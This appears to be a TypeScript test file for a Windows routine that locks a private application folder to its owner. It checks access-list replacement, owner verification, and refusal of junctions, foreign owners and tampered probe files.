    for (const [, , options] of execFile.mock.calls.slice(2)) {
      expect(options).toMatchObject({ timeout: 30_000, killSignal: 'SIGKILL' });
    }
    expect(JSON.stringify(restores)).not.toMatch(/S-1-3-4|;OW\)/);
  });

  const nativeApplies = () => execFile.mock.calls.filter(([, , opts]) => opts.env?.COWORK_ACL_ENTRY);

  it('uses only the checked DACL when a standard account lacks restore privilege', async () => {
    const dir = mindshub();
    const deny = '(D;OICI;FW;;;LS)';
    windowsTools({ saved: `D:AI${deny}(A;OICI;FA;;;WD)`, restoreFailsFor: dir, restoreFailsWith: 1300 });
    expect(await restrictToOwnerOnWindows(dir, { ...WINDOWS, verifyList: true })).toEqual(LISTED);
    const calls = nativeApplies();
    expect(calls).toHaveLength(1);
    expect(calls[0][2].env).toMatchObject({
      COWORK_ACL_ENTRY: dir,
      COWORK_ACL_LIST: OWNER_ONLY.replace('D:PAI', `D:PAI${deny}`),
      COWORK_ACL_USER: USER,
    });
    expect(powershellScript(calls[0][1])).not.toContain(dir);
  });

  it('verifies the repaired list of an entry below the private directory', async () => {
    const dir = mindshub();
    const config = folder(path.join(dir, 'config'), 0o700);
    const list = `D:AI(A;OICI;FA;;;${ANOTHER_ACCOUNT})(A;OICIID;FA;;;${USER})`;
    windowsTools({ owners: { [config]: { sddl: `O:${USER}G:${USER}${list}` } }, lists: { [config]: list }, restoreFailsFor: config, restoreFailsWith: 1300 });
    expect(await restrictToOwnerOnWindows(dir, { ...WINDOWS, entries: ['config'] })).toEqual(LISTED);
    expect(nativeApplies()[0][2].env.COWORK_ACL_LIST).not.toContain(ANOTHER_ACCOUNT);
  });

  it.each([new Error('timeout'), INHERITED, ''])('refuses failed or unverified standard-account repairs (%s)', async (nativeResult) => {
    const dir = mindshub();
    windowsTools({ restoreFailsFor: dir, restoreFailsWith: 1300, nativeResult });
    await expect(restrictToOwnerOnWindows(dir, WINDOWS)).rejects.toThrow(new PrivateFolderError('access-list', dir));
    expect(nativeApplies()).toHaveLength(1);
    windowsTools();
    expect((await restrictToOwnerOnWindows(dir, WINDOWS)).closedThisRun).toBe(true);
  });

  it('does not attempt a native ACL update in Constrained Language', async () => {
    const dir = mindshub();
    windowsTools({ restoreFailsFor: dir, restoreFailsWith: 1300, languageMode: 'ConstrainedLanguage', volumeFileSystem: 'NTFS' });
    await expect(restrictToOwnerOnWindows(dir, WINDOWS)).rejects.toThrow(new PrivateFolderError('access-list', dir));
    expect(nativeApplies()).toHaveLength(0);
  });

  /* Any account that held WRITE_DAC on the folder before the upgrade, such as
   * one whose parent folder under C:\ grants it full control, could have
   * added a grant of its own, and OWNER RIGHTS gives whoever owns the folder
   * full control. The list replaces both, and keeps the folder's own deny
   * entries, which only take rights away. */
  it.each([
    ['OWNER RIGHTS', '(A;OICI;FA;;;OW)'],
    ['another account', '(A;OICI;0x1200a9;;;S-1-5-21-9-9-9-1500)'],
    ['LOCAL SERVICE, by its alias', '(A;OICI;0x1200a9;;;LS)'],
    ['a grant with a condition', '(XA;OICI;FA;;;WD;(Member_of {SID(WD)}))'],
  ])('replaces an owner-only list that also grants %s, keeping only the folder’s own deny entries, and records the finished apply', async (_case, grant) => {
    const dir = mindshub();
    windowsTools({ saved: OWNER_ONLY });
    await restrictToOwnerOnWindows(dir, WINDOWS);
    restores = [];
    execFile.mockClear();
    const deny = '(D;OICI;0x2;;;S-1-5-21-9-9-9-1501)';
    // No inherited entry, which fails the check on its own: only the grant can make this apply run.
    windowsTools({ saved: `${OWNER_ONLY.replace('D:PAI', `D:PAI${deny}`)}${grant}` });

    expect(await restrictToOwnerOnWindows(dir, WINDOWS)).toEqual(LISTED);

    expect(restores).toEqual([{ name: `\ufeff${path.basename(dir)}`, sddl: OWNER_ONLY.replace('D:PAI', `D:PAI${deny}`) }]);
    expect(sddlIsOwnerOnly(restores[0].sddl, USER)).toBe(true);
  });

  /* Such a list may hold the folder's own deny entries, which the
   * replacement keeps only when it can read them. */
  it.each([
    ['ends inside an entry', `D:PAI(D;OICI;SD;;;${USER})(A;OICI;FA;;;SY`],
    ['holds something other than entries', `D:PAI(D;OICI;SD;;;${USER})X(A;OICI;FA;;;SY)`],
  ])('refuses a folder whose saved list %s, before it changes anything', async (_case, saved) => {
    const dir = mindshub();
    windowsTools({ saved, keepsAccessLists: true });

    await expect(restrictToOwnerOnWindows(dir, WINDOWS)).rejects.toMatchObject({ refusal: 'access-list', entry: dir });

    expect(applies()).toEqual([]);
    expect(() => ownerOnlySddl(saved, USER)).toThrow('Windows saved an access list Cowork can’t read whole');
  });

  it('refuses a folder whose list it can’t save before it changes anything', async () => {
    const dir = mindshub();
    windowsTools({ saved: null, keepsAccessLists: true });

    await expect(restrictToOwnerOnWindows(dir, WINDOWS)).rejects.toMatchObject({ refusal: 'access-list', entry: dir });

    expect(applies()).toEqual([]);
    expect(fs.readdirSync(dir)).toEqual([]);
  });

  /* WDAC and AppLocker put PowerShell in Constrained Language mode, which
   * refuses a method call on most types, New-Object, Add-Type and most type
   * literals. The user's SID comes from whoami instead, which prints the SID
   * of the token it inherits from Cowork. */
  it('reads the user’s SID from whoami by its full System32 path, and each owner from Get-Acl’s SDDL in a script Constrained Language mode allows', async () => {
    const dir = mindshub();
    windowsTools();
    process.env.PSModulePath = 'C:\\Program Files\\PowerShell\\7\\Modules';
    try {
      await restrictToOwnerOnWindows(dir, WINDOWS);
    } finally {
      delete process.env.PSModulePath;
    }

    expect(execFile.mock.calls.filter(([cmd]) => cmd === WHOAMI).map(([, args]) => args)).toEqual([['/user', '/fo', 'csv', '/nh']]);
    const [, args, opts] = execFile.mock.calls.find(([cmd]) => cmd === POWERSHELL)!;
    const script = powershellScript(args as string[]);
    expect(script).toContain('(Get-Acl -LiteralPath $p).Sddl');
    // A junction or a symbolic link, by its reparse tag, which LinkType reads.
    expect(script).toContain('$item = Get-Item -LiteralPath $p -Force');
    expect(script).toContain("if ($item.Attributes -match 'ReparsePoint')");
    expect(script).toContain("if (@('Junction', 'SymbolicLink') -contains $kind) { 'link' }");
    expect(script).not.toMatch(/::|New-Object|Add-Type|\[[A-Za-z]|\.[A-Za-z]\w*\(/);
    expect(Object.keys((opts as { env: Record<string, string> }).env).map((key) => key.toUpperCase())).not.toContain('PSMODULEPATH');
  });

  it.each([
    ['prints no SID', 'INFO: no user\r\n'],
    ['prints a SID-shaped field that is no SID', '"desktop-example\\example","S-1-5-21-x"\r\n'],
    ['prints two lines', `${whoamiAnswer(USER)}${whoamiAnswer(USER)}`],
  ])('rejects, and reads no owner, when whoami %s', async (_case, answer) => {
    const dir = mindshub();
    windowsTools();
    const tools = execFile.getMockImplementation()!;
    execFile.mockImplementation((cmd: string, args: string[], opts: unknown, cb: (err: Error | null, stdout?: string) => void) =>
      cmd === WHOAMI ? cb(null, answer) : tools(cmd, args, opts, cb),
    );

    await expect(readWindowsOwners([dir])).rejects.toThrow('whoami did not report the user’s SID');
    expect(ownerReads).toEqual([]);
  });

  it.each([
    ['the user', USER, true],
    ['Administrators', 'S-1-5-32-544', true],
    ['SYSTEM', 'S-1-5-18', true],
    ['another account', ANOTHER_ACCOUNT, false],
  ])('accepts a folder %s owns: %s', async (_owner, sid, accepted) => {
    expect(isAcceptedOwner(sid, USER)).toBe(accepted);
    const dir = mindshub();
    windowsTools({ owners: { [dir]: sid } });

    const refusal = await refusalOf(restrictToOwnerOnWindows(dir, WINDOWS));

    if (accepted) {
      expect(refusal).toBeNull();
      expect(applies()).toHaveLength(1);
    } else {
      expect(refusal).toBeInstanceOf(PrivateFolderError);
      expect(refusal).toMatchObject({ refusal: 'another-owner', entry: dir });
      expect(applies()).toEqual([]);
    }
  });

  /* SDDL writes well-known owners as aliases, and the account with RID 500 as
   * `LA`, as a CI runner's built-in Administrator shows. */
  it.each([
    ['BA', USER, true],
    ['SY', USER, true],
    ['LA', 'S-1-5-21-1-2-3-500', true],
    ['LA', USER, false],
    ['BU', USER, false],
  ])('reads the owner %s for the user %s as accepted: %s', async (alias, user, accepted) => {
    const dir = mindshub();
    windowsTools({ user, owners: { [dir]: alias } });

    const refusal = await refusalOf(restrictToOwnerOnWindows(dir, WINDOWS));

    expect(refusal === null).toBe(accepted);
  });

  it.each([
    ['LS', 'S-1-5-19'],
    ['WD', 'S-1-1-0'],
    ['BU', 'S-1-5-32-545'],
    ['LA', 'S-1-5-21-1-2-3-500'],
    ['DA', 'DA'],
    ['S-1-5-21-9-9-9-1002', 'S-1-5-21-9-9-9-1002'],
  ])('reports the owner SDDL writes as %s as %s', async (written, sid) => {
    const dir = mindshub();
    windowsTools({ user: 'S-1-5-21-1-2-3-500', owners: { [dir]: written } });

    const { user, owners } = await readWindowsOwners([dir]);
    expect({ user, owners }).toEqual({ user: 'S-1-5-21-1-2-3-500', owners: [{ kind: 'owner', sid }] });
  });

  /* Get-Acl reports a path it can't find as gone, as it would one whose name
   * the UTF-8 list could not carry. Only Node's own answer can say a path is
   * gone. */
  it('reads an owner Get-Acl reports gone as unreached while Node still finds the path, and as gone once it is', async () => {
    const dir = mindshub();
    const removed = path.join(dir, 'removed');
    windowsTools({ owners: { [dir]: 'gone', [removed]: 'gone' } });

    expect(await readWindowsOwners([dir, removed])).toEqual({ user: USER, owners: [{ kind: 'unreached' }, { kind: 'gone' }], grantingOthers: new Set(), lists: new Map() });
  });

  /* Anything but one `denied`, `gone` or `sid:<SID>` line for each link is
   * no answer, so the walk names nothing by it and runs again. */
  it.each([
    ['one line too few', (links: string[]) => linkOwnerReadAnswer(links.slice(1), () => USER)],
    ['one line too many', (links: string[]) => linkOwnerReadAnswer([...links, links[0]], () => USER)],
    ['a line that is no owner', () => `sid:${USER}\r\nWARNING: the owner could not be read\r\n`],
    ['an owner that is no SID', () => `sid:${USER}\r\nsid:LOCAL SERVICE\r\n`],
  ])('rejects a link owner read whose output has %s', async (_case, output) => {
    const dir = mindshub();
    windowsTools({ linkOwnerReadOutput: output });

    await expect(readLinkOwners([path.join(dir, 'a'), path.join(dir, 'b')])).rejects.toThrow('Windows did not report the owners of the links');
    expect(linkOwnerReads).toHaveLength(1);
  });

  it('refuses a folder Get-Acl reports gone while it is there, naming it as possibly another account’s, before the list', async () => {
    const dir = mindshub();
    windowsTools({ owners: { [dir]: 'gone' } });

    const refusal = await refusalOf(restrictToOwnerOnWindows(dir, WINDOWS));

    expect(refusal).toMatchObject({ refusal: 'owner-unreadable', entry: dir });
    expect(applies()).toEqual([]);
  });

  /* Node's lstat follows a junction that leads to a volume name, such as
   * `\??\Volume{GUID}\`, and Get-Acl reads the owner of what it leads to, so
   * only the owner read's LinkType finds it. */
  it.each([
    ['.claude-mindshub', (dir: string) => dir],
    ['config', (dir: string) => folder(path.join(dir, 'config'), 0o700)],
  ])('refuses %s when the owner read reports it as a junction or a symbolic link, naming it, before the list', async (_case, linkedIn) => {
    const dir = mindshub();
    const linked = linkedIn(dir);
    windowsTools({ owners: { [linked]: 'link' } });

    const refusal = await refusalOf(restrictToOwnerOnWindows(dir, { ...WINDOWS, entries: ['config', 'tasks'] }));

    expect(refusal).toBeInstanceOf(PrivateFolderError);
    expect(refusal).toMatchObject({ refusal: 'link', entry: linked });
    expect(applies()).toEqual([]);
  });

  it('refuses tasks, made once the list is on, when the owner read then reports it as a junction, naming it', async () => {
    const dir = mindshub();
    const tasks = path.join(dir, 'tasks');
    windowsTools({ owners: { [tasks]: 'link' } });

    const refusal = await refusalOf(restrictToOwnerOnWindows(dir, { ...WINDOWS, entries: ['config', 'tasks'] }));

    expect(refusal).toMatchObject({ refusal: 'link', entry: tasks });
    expect(applies()).toHaveLength(1);
  });

  /* libuv's lstat follows a junction that leads to `\??\Volume{GUID}\`, so
   * one whose target is missing reads as ENOENT while mkdir finds its name
   * taken. The account that made it can make the target appear later, and
   * Claude Code would then write into that account's folder. Windows lists
   * names without case, so `CONFIG` holds config's name. */
  it.each([
    ['config', 'config'],
    ['tasks', 'tasks'],
    ['config', 'CONFIG'],
  ])('refuses %s, listed as %s, when lstat finds nothing there, as a junction to a missing folder, naming it as a link, before any owner read or list', async (name, listed) => {
    const dir = mindshub();
    folder(path.join(dir, listed), 0o700);
    const entry = path.join(dir, name);
    control.lstatMissing = new Set([entry]);
    windowsTools();

    const refusal = await refusalOf(restrictToOwnerOnWindows(dir, { ...WINDOWS, entries: ['config', 'tasks'] }));

    expect(refusal).toBeInstanceOf(PrivateFolderError);
    expect(refusal).toMatchObject({ refusal: 'link', entry });
    expect(ownerReads).toEqual([]);
    expect(applies()).toEqual([]);
  });

  /* Another Cowork user's first task in a shared checkout left
   * .claude-mindshub with that account's owner-only list, so Windows denies
   * the user the lstat of config. The folder's owner says which case it is. */
  it.each([
    ['EPERM', 'another account’s', ANOTHER_ACCOUNT, (dir: string) => ({ refusal: 'another-owner', entry: dir })],
    ['EACCES', 'another account’s', ANOTHER_ACCOUNT, (dir: string) => ({ refusal: 'another-owner', entry: dir })],
    ['EPERM', 'unreadable', 'denied', (dir: string) => ({ refusal: 'owner-unreadable', entry: path.join(dir, 'config') })],
    ['EPERM', 'a link', 'link', (dir: string) => ({ refusal: 'link', entry: dir })],
  ] as const)('refuses config, whose lstat fails with %s, by the folder’s owner when that is %s, before the list', async (code, _owner, folderOwner, expected) => {
    const dir = mindshub();
    const config = folder(path.join(dir, 'config'), 0o700);
    control.lstatFails = new Map([[config, code]]);
    windowsTools({ owners: { [dir]: folderOwner } });

    const refusal = await refusalOf(restrictToOwnerOnWindows(dir, { ...WINDOWS, entries: ['config', 'tasks'] }));

    expect(refusal).toBeInstanceOf(PrivateFolderError);
    expect(refusal).toMatchObject(expected(dir));
    expect(ownerReads).toEqual([[dir]]);
    expect(applies()).toEqual([]);
  });

  it('refuses config, whose lstat Windows denies, naming it as possibly another account’s, when the folder’s owner read fails too', async () => {
    const dir = mindshub();
    const config = folder(path.join(dir, 'config'), 0o700);
    control.lstatFails = new Map([[config, 'EPERM']]);
    windowsTools({ ownerReadFails: true });

    const refusal = await refusalOf(restrictToOwnerOnWindows(dir, { ...WINDOWS, entries: ['config', 'tasks'] }));

    expect(refusal).toBeInstanceOf(PrivateFolderError);
    expect(refusal).toMatchObject({ refusal: 'owner-unreadable', entry: config });
    expect(ownerReads).toEqual([[dir]]);
    expect(applies()).toEqual([]);
  });

  /* The user's own folder leaves the denial unexplained. */
  it.each([
    ['the user', USER],
    ['Administrators', 'S-1-5-32-544'],
    ['SYSTEM', 'S-1-5-18'],
  ])('lets the denied lstat of config stand, after reading the folder’s owner, when %s owns the folder', async (_owner, sid) => {
    const dir = mindshub();
    const config = folder(path.join(dir, 'config'), 0o700);
    control.lstatFails = new Map([[config, 'EPERM']]);
    windowsTools({ owners: { [dir]: sid } });

    const refusal = await refusalOf(restrictToOwnerOnWindows(dir, { ...WINDOWS, entries: ['config', 'tasks'] }));

    expect(refusal).not.toBeInstanceOf(PrivateFolderError);
    expect(refusal).toMatchObject({ code: 'EPERM', message: `EPERM: forced by test, lstat '${config}'` });
    expect(ownerReads).toEqual([[dir]]);
    expect(applies()).toEqual([]);
  });

  /* The same shared checkout after someone removed config: lstat finds no
   * config, and Windows denies the user the listing of the folder that would
   * tell a missing config from a junction to a missing folder. The folder's
   * owner says which case it is, and the refusal names the folder, since
   * config is gone. */
  it.each([
    ['EPERM', 'another account’s', ANOTHER_ACCOUNT, 'another-owner'],
    ['EACCES', 'another account’s', ANOTHER_ACCOUNT, 'another-owner'],
    ['EPERM', 'unreadable', 'denied', 'owner-unreadable'],
    ['EPERM', 'a link', 'link', 'link'],
  ] as const)('refuses a missing config in a folder whose listing fails with %s, naming the folder by its owner when that is %s, before the list', async (code, _owner, folderOwner, expected) => {
    const dir = mindshub();
    control.readdirFails = new Map([[dir, code]]);
    windowsTools({ owners: { [dir]: folderOwner } });

    const refusal = await refusalOf(restrictToOwnerOnWindows(dir, { ...WINDOWS, entries: ['config', 'tasks'] }));

    expect(refusal).toBeInstanceOf(PrivateFolderError);
    expect(refusal).toMatchObject({ refusal: expected, entry: dir });
    expect(ownerReads).toEqual([[dir]]);
    expect(applies()).toEqual([]);
  });

  it('refuses a missing config in a folder whose listing Windows denies, naming the folder as possibly another account’s, when the folder’s owner read fails too', async () => {
    const dir = mindshub();
    control.readdirFails = new Map([[dir, 'EPERM']]);
    windowsTools({ ownerReadFails: true });

    const refusal = await refusalOf(restrictToOwnerOnWindows(dir, { ...WINDOWS, entries: ['config', 'tasks'] }));

    expect(refusal).toBeInstanceOf(PrivateFolderError);
    expect(refusal).toMatchObject({ refusal: 'owner-unreadable', entry: dir });
    expect(ownerReads).toEqual([[dir]]);
    expect(applies()).toEqual([]);
  });

  it('lets the denied listing of the folder stand, after reading its owner, when the user owns it', async () => {
    const dir = mindshub();
    control.readdirFails = new Map([[dir, 'EPERM']]);
    windowsTools({ owners: { [dir]: USER } });

    const refusal = await refusalOf(restrictToOwnerOnWindows(dir, { ...WINDOWS, entries: ['config', 'tasks'] }));

    expect(refusal).not.toBeInstanceOf(PrivateFolderError);
    expect(refusal).toMatchObject({ code: 'EPERM', message: `EPERM: forced by test, scandir '${dir}'` });
    expect(ownerReads).toEqual([[dir]]);
    expect(applies()).toEqual([]);
  });

  it('refuses tasks made as a junction to a missing folder while the list is applied, which mkdir finds taken, naming it as a link', async () => {
    const dir = mindshub();
    const tasks = path.join(dir, 'tasks');
    windowsTools({
      duringApply: () => {
        fs.mkdirSync(tasks);
        control.lstatMissing = new Set([tasks]);
      },
    });

    const refusal = await refusalOf(restrictToOwnerOnWindows(dir, { ...WINDOWS, entries: ['config', 'tasks'] }));

    expect(refusal).toMatchObject({ refusal: 'link', entry: tasks });
    expect(applies()).toHaveLength(1);
  });

  it('refuses a config that is the user’s file, not a folder, once the list is on', async () => {
    const dir = mindshub();
    const config = write(path.join(dir, 'config'), 0o600);
    windowsTools();

    await expect(restrictToOwnerOnWindows(dir, { ...WINDOWS, entries: ['config', 'tasks'] })).rejects.toThrow(new PrivateFolderError('not-a-folder', config));
    expect(applies()).toHaveLength(1);
  });

  /* Another account that could change config's list while the folder was
   * open could give itself a grant there that every file Claude Code writes
   * in config later inherits, and the folder's own list doesn't replace it. */
  it.each(['config', 'tasks'])('removes a grant to another account placed on %s, read once the folder’s own list is on, and keeps what it inherits', async (name) => {
    const dir = mindshub();
    const entry = folder(path.join(dir, name), 0o700);
    const inherited = `(A;OICIID;FA;;;SY)(A;OICIID;FA;;;BA)(A;OICIID;FA;;;${USER})`;
    const list = `D:AI(A;OICI;FA;;;LS)${inherited}`;
    windowsTools({ owners: { [entry]: { sddl: `O:${USER}G:${USER}${list}` } }, lists: { [entry]: list } });

    expect(await restrictToOwnerOnWindows(dir, { ...WINDOWS, entries: ['config', 'tasks'] })).toEqual(LISTED);

    expect(applies().map(([, args]) => (args as string[])[0])).toEqual([path.dirname(dir), dir]);
    expect(restores).toEqual([
      { name: `\ufeff${path.basename(dir)}`, sddl: OWNER_ONLY },
      { name: `\ufeff${name}`, sddl: `D:AI${inherited}` },
    ]);
  });

  /* The `ID` mark is a bit any account that can change config's list can set
   * on a grant of its own. On a list protected from the folder's, no new list
   * of the folder ever replaces it; on any other, the folder's new list
   * passes down no such grant. Either way Claude Code's files in config would
   * inherit it. */
  it.each([
    ['a list protected from the folder’s', `D:PAI(A;OICIID;FA;;;LS)(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;${USER})`, `D:PAI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;${USER})`],
    ['a list that takes the folder’s', `D:AI(A;OICIID;FA;;;${ANOTHER_ACCOUNT})(A;OICIID;FA;;;${USER})`, `D:AI(A;OICIID;FA;;;${USER})`],
  ])('removes a grant to another account marked inherited on config, on %s', async (_case, list, kept) => {
    const dir = mindshub();
    const config = folder(path.join(dir, 'config'), 0o700);
    windowsTools({ owners: { [config]: { sddl: `O:${USER}G:${USER}${list}` } }, lists: { [config]: list } });

    expect(await restrictToOwnerOnWindows(dir, { ...WINDOWS, entries: ['config', 'tasks'] })).toEqual(LISTED);

    expect(restores).toEqual([
      { name: `\ufeff${path.basename(dir)}`, sddl: OWNER_ONLY },
      { name: '\ufeffconfig', sddl: kept },
    ]);
  });

  it('refuses config, naming it as a folder it could not give a private list, when Windows refuses the list without the grant', async () => {
    const dir = mindshub();
    const config = folder(path.join(dir, 'config'), 0o700);
    const list = `D:AI(A;OICI;FA;;;${ANOTHER_ACCOUNT})(A;OICIID;FA;;;${USER})`;
    windowsTools({ owners: { [config]: { sddl: `O:${USER}G:${USER}${list}` } }, lists: { [config]: list }, restoreFailsFor: config });

    await expect(restrictToOwnerOnWindows(dir, { ...WINDOWS, entries: ['config', 'tasks'] })).rejects.toThrow(new PrivateFolderError('access-list', config));
  });

  /* A share that records no owner leaves the owners uncompared, never a link. */
  it('refuses config that the owner read reports as a junction on a network share that records no owner, rather than use the folder as it is', async () => {
    const dir = mindshub();
    control.networkShares.set(dir, '\\\\nas\\share\\repo\\.claude-mindshub');
    const config = folder(path.join(dir, 'config'), 0o700);
    windowsTools({ owners: { [dir]: 'S-1-22-1-1000', [config]: 'link' }, probeOwner: 'S-1-22-1-1000' });

    const refusal = await refusalOf(restrictToOwnerOnWindows(dir, { ...WINDOWS, entries: ['config', 'tasks'] }));

    expect(refusal).toMatchObject({ refusal: 'link', entry: config });
    expect(applies()).toEqual([]);
  });

  /* Win32 refuses a path of 260 characters or more, or one whose folder part
   * has 248 or more, without `\\?\`; a read-back that failed would apply the
   * list again at every use, and Windows would rewrite every checkout below. */
  it('gives icacls `\\\\?\\` when it reads back the list of a folder whose path needs it', async () => {
    const dir = folder(path.join(root, 'r'.repeat(250 - root.length - 1)), 0o755);
    expect(dir.length).toBe(250);
    namespacedPaths.asOnWindows = true;
    windowsTools({ saved: OWNER_ONLY });
    await restrictToOwnerOnWindows(dir, WINDOWS);
    execFile.mockClear();

    expect(await restrictToOwnerOnWindows(dir, WINDOWS)).toMatchObject({ closedThisRun: false });

    const saves = execFile.mock.calls.filter(([cmd, args]) => cmd === ICACLS && (args as string[]).includes('/save')).map(([, args]) => (args as string[])[0]);
    expect(saves).toEqual([`\\\\?\\${dir}`]);
  });

  /* A %TEMP% such as C:\Temp inherits Authenticated Users: Modify, so another
   * account could rewrite the owner read's list of paths, or the list `icacls
   * /save` writes, between Cowork's write and its read. */
  describe('the folder the Windows tools’ files go in', () => {
    let profile: string;
    beforeEach(() => {
      profile = folder(path.join(root, 'profile'), 0o700);
    });

    /* The folders each file went in, with the profile and temp folder given,
     * on Windows, which is where the choice is made. The second visit reads
     * the list back, once the first recorded a finished apply. */
    async function filesIn(temp: string): Promise<{ list: string; saved: string; restored: string }> {
      const dir = mindshub();
      const seen = { list: '', saved: '', restored: '' };
      windowsTools();
      const tools = execFile.getMockImplementation()!;
      execFile.mockImplementation((cmd: string, args: string[], opts: { env?: Record<string, string> }, cb: (err: Error | null, stdout?: string) => void) => {
        if (cmd === POWERSHELL && opts.env?.COWORK_PRIVATE_PATHS_FILE !== undefined) seen.list = path.dirname(path.dirname(opts.env.COWORK_PRIVATE_PATHS_FILE));
        if (cmd === ICACLS && args.includes('/save')) seen.saved = path.dirname(path.dirname(args[2]));
        if (cmd === ICACLS && args.includes('/restore')) seen.restored = path.dirname(path.dirname(args[2]));
        return tools(cmd, args, opts, cb);
      });
      await asWindowsProcess({ profile, temp }, async () => {
        await restrictToOwnerOnWindows(dir, WINDOWS);
        await restrictToOwnerOnWindows(dir, WINDOWS);
      });
      return seen;
    }

    it('is the profile when the temp folder is outside it', async () => {
      const shared = folder(path.join(root, 'shared-temp'), 0o777);

      expect(await filesIn(shared)).toEqual({ list: profile, saved: profile, restored: profile });
      expect(fs.readdirSync(shared)).toEqual([]);
    });

    it('is the temp folder when its real path is inside the profile', async () => {
      const temp = folder(path.join(profile, 'AppData', 'Local', 'Temp'), 0o700);

      expect(await filesIn(temp)).toEqual({ list: temp, saved: temp, restored: temp });
    });

    it('is the profile when the temp folder is a link from inside the profile to a folder outside it', async () => {
      const shared = folder(path.join(root, 'shared-temp'), 0o777);
      const linked = path.join(profile, 'Temp');
      fs.symlinkSync(shared, linked);

      expect(await filesIn(linked)).toEqual({ list: profile, saved: profile, restored: profile });
    });
  });

  const probes = () => ownerReads.filter((paths) => paths.length === 1 && isProbe(paths[0]));

  /* On a local volume the account that owns the folder controls its list, so
   * it can make itself the owner of any file made in it, a held probe
   * included: share mode 0 does not stop an open for WRITE_OWNER alone. A
   * probe there can't tell a volume that records no owner from that account. */
  describe('when the folder’s owner is another account’s, on a local volume', () => {
    it('refuses it without a probe or an apply, though a probe would read as that account’s, when the volume keeps access lists', async () => {
      const dir = mindshub();
      windowsTools({ owners: { [dir]: ANOTHER_ACCOUNT }, probeOwner: ANOTHER_ACCOUNT, keepsAccessLists: true });

      const refusal = await refusalOf(restrictToOwnerOnWindows(dir, { ...WINDOWS, entries: ['config', 'tasks'] }));

      expect(refusal).toBeInstanceOf(PrivateFolderError);
      expect(refusal).toMatchObject({ refusal: 'another-owner', entry: dir });
      expect(probes()).toEqual([]);
      expect(volumeQuestions()).toHaveLength(1);
      expect(execFile.mock.calls.filter(([cmd]) => cmd === ICACLS)).toEqual([]);
      expect(warnings(KEEPS_NO_MODES)).toEqual([]);
      expect(fs.readdirSync(dir)).toEqual([]);
    });

    it.each([
      ['Windows can’t say whether the volume keeps access lists', { keepsAccessLists: null }],
      ['Windows cannot identify the filesystem under Constrained Language', { languageMode: 'ConstrainedLanguage', volumeFileSystem: 'Unknown' }],
    ])('refuses it as another account’s when %s', async (_case, tools: Tools) => {
      const dir = mindshub();
      windowsTools({ owners: { [dir]: ANOTHER_ACCOUNT }, probeOwner: ANOTHER_ACCOUNT, ...tools });

      const refusal = await refusalOf(restrictToOwnerOnWindows(dir, WINDOWS));

      expect(refusal).toMatchObject({ refusal: 'another-owner', entry: dir });
      expect(probes()).toEqual([]);
      expect(applies()).toEqual([]);
    });

    /* Windows reports the real path of a folder on a share, a mapped drive's
     * included, as a UNC path. */
    it.each([
      ['\\\\nas\\share\\repo\\.claude-mindshub', true],
      ['\\\\?\\UNC\\nas\\share\\repo\\.claude-mindshub', true],
      ['\\\\?\\C:\\repo\\.claude-mindshub', false],
      ['\\\\.\\C:\\repo\\.claude-mindshub', false],
      ['C:\\repo\\.claude-mindshub', false],
    ])('makes a probe only where Windows reports the real path %s, a network share’s: %s', async (real, onShare) => {
      const dir = mindshub();
      control.networkShares.set(dir, real);
      windowsTools({ owners: { [dir]: 'S-1-22-1-1000' }, probeOwner: 'S-1-22-1-1000', keepsAccessLists: true });

      const refusal = await refusalOf(restrictToOwnerOnWindows(dir, WINDOWS));

      expect(probes()).toHaveLength(onShare ? 1 : 0);
      expect(refusal === null).toBe(onShare);
    });
  });

  /* A network share that maps no owner reports a foreign owner for every
   * entry. There a probe Cowork makes in the folder tells such a share from a
   * folder another account really owns. */
  describe('when the folder’s owner is another account’s, on a network share', () => {
    const mindshubOnShare = () => {
      const dir = mindshub();
      control.networkShares.set(dir, '\\\\nas\\share\\repo\\.claude-mindshub');
      return dir;
    };

    it('uses the folder as it is, with a warning, when a probe it makes reports a foreign owner too', async () => {
      const dir = mindshubOnShare();
      windowsTools({ owners: { [dir]: 'S-1-22-1-1000' }, probeOwner: 'S-1-22-1-1000' });

      expect(await restrictToOwnerOnWindows(dir, { ...WINDOWS, entries: ['config', 'tasks'] })).toEqual(USED_AS_IT_IS);

      expect(probes()).toHaveLength(1);
      expect(applies()).toEqual([]);
      expect(fs.readdirSync(dir)).toEqual([]);
      const warned = warnings(KEEPS_NO_MODES);
      expect(warned).toHaveLength(1);
      expect(warned[0][3]).toContain('owner_not_kept');
    });

    it('refuses it when a probe it makes reports the user as its owner, so the folder’s owner is real', async () => {
      const dir = mindshubOnShare();
      windowsTools({ owners: { [dir]: ANOTHER_ACCOUNT } });

      const refusal = await refusalOf(restrictToOwnerOnWindows(dir, WINDOWS));

      expect(refusal).toMatchObject({ refusal: 'another-owner', entry: dir });
      expect(probes()).toHaveLength(1);
      expect(applies()).toEqual([]);
      expect(fs.readdirSync(dir)).toEqual([]);
    });

    /* The account that owns the folder controls its list, so it can delete
     * the probe and put a file of its own at that name before Get-Acl reads
     * it. Held with share mode 0 on Windows, the probe can't be deleted; the
     * path must still name it once the read is done. */
    it('refuses it when another account swaps the probe for a file of its own while its owner is read, and leaves that file alone', async () => {
      const dir = mindshubOnShare();
      let swapped = '';
      windowsTools({
        owners: { [dir]: ANOTHER_ACCOUNT },
        probeOwner: ANOTHER_ACCOUNT,
        duringOwnerRead: (paths) => {
          if (paths.length !== 1 || !isProbe(paths[0])) return;
          fs.rmSync(paths[0]);
          fs.writeFileSync(paths[0], 'theirs');
          swapped = paths[0];
        },
      });

      const refusal = await refusalOf(restrictToOwnerOnWindows(dir, WINDOWS));

      expect(refusal).toMatchObject({ refusal: 'another-owner', entry: dir });
      expect(swapped).not.toBe('');
      expect(applies()).toEqual([]);
      expect(warnings(KEEPS_NO_MODES)).toEqual([]);
      expect(fs.readFileSync(swapped, 'utf8')).toBe('theirs');
    });

    /* The check after the read can't see a swap that is undone before it: the
     * account moves the probe aside, lets Get-Acl read a file of its own at
     * the probe's name, then puts the probe back. Only the share mode 0 hold
     * stops that, so on Windows the probe is opened with libuv's
     * UV_FS_O_EXLOCK, and the account's first rename fails. Owners here go by
     * inode, as Windows reads them. */
    it('holds the probe with share mode 0 on Windows, so another account can’t move it aside while its owner is read and then put it back', async () => {
      const dir = mindshubOnShare();
      const profile = folder(path.join(root, 'profile'), 0o700);
      const temp = folder(path.join(profile, 'Temp'), 0o700);
      const theirs = new Set<bigint>();
      const attempts: string[] = [];
